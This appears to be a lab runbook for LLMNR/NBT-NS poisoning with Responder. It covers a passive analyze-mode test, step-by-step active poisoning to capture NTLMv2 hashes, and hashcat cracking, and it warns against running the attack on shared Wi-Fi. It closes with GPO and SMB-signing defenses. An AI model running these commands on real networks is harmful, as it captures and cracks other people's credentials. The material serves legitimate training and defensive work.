# LLMNR / NBT-NS Poisoning — Attack Runbook

## What it is
LLMNR (Link-Local Multicast Name Resolution) and NBT-NS are fallback name-resolution
protocols Windows uses when DNS fails. They are **enabled by default**. When a Windows
machine looks up a name that DNS can't resolve, it shouts a query to the whole local
network ("who is `fileserv`?"). An attacker on the same network answers "that's me",
the victim connects and **authenticates**, and the attacker captures the victim's
NetNTLMv2 hash — which can then be cracked offline or relayed.

Because it relies on **local multicast/broadcast (Layer 2)**, this attack ONLY works on
a local network. It cannot be done across the internet or inside AWS/Azure (cloud
networks block L2 broadcast).

## Tools
- **Responder** — installed at `/opt/Responder/Responder.py` in WSL (Ubuntu).
  Dependency note: needed `apt-get install -y python3-aioquic` (already done).
- Run it as root with the LAN interface (here: `eth6`, your Wi-Fi 192.168.18.0/24).

## What we demonstrated on this machine (passive / safe)
Analyze mode watches the traffic without answering anyone:

```bash
cd /opt/Responder
sudo python3 Responder.py -I eth6 -A
```

Then a failed lookup from Windows (`ping fakehostabc123`, `net use \\fakehostabc123\share`)
produced, in `/opt/Responder/logs/Analyzer-Session.log`:

```
[Analyze mode: LLMNR] Request by 192.168.18.101 for fakehostabc123, ignoring
```

This proves LLMNR is **active and exploitable** on the network.

## IMPORTANT — authorization
Active poisoning (below) answers EVERYONE's broadcast queries, so it attacks every
device on the network. Our scan showed **other people's devices** on this Wi-Fi
(192.168.18.34, .43, .64). **Do not run poison mode on a shared Wi-Fi.** Only run it on
a network and devices you own/control — e.g. a lab router, a personal hotspot with only
your two machines, or an isolated VLAN.

## Full hash capture (run only on an isolated network you control)
You need a **second Windows machine as the victim** (the attacker and victim must be
different hosts — on this laptop WSL shares the host's IP, so the host would just talk
to itself).

1. Attacker (WSL/Kali), poison + verbose:
   ```bash
   cd /opt/Responder
   sudo python3 Responder.py -I <iface> -wv
   ```
2. Victim (Windows): trigger a failed single-label lookup, e.g. open Explorer and type
   `\\fileserv01\share`, or run `net use \\fileserv01\x`.
3. Responder answers, the victim authenticates, and you get:
   ```
   [SMB] NTLMv2-SSP Hash : victimuser::DOMAIN:<hash...>
   ```
   Hashes are saved in `/opt/Responder/logs/`.
4. Crack offline:
   ```bash
   hashcat -m 5600 captured_hash.txt /usr/share/wordlists/rockyou.txt
   ```

## Defenses (for the write-up)
- Disable LLMNR via GPO: *Computer Config → Admin Templates → Network → DNS Client →
  Turn off multicast name resolution = Enabled* (sets `EnableMulticast=0`).
- Disable NBT-NS on each adapter (or via DHCP option 001).
- Enforce SMB signing to blunt the relay variant.
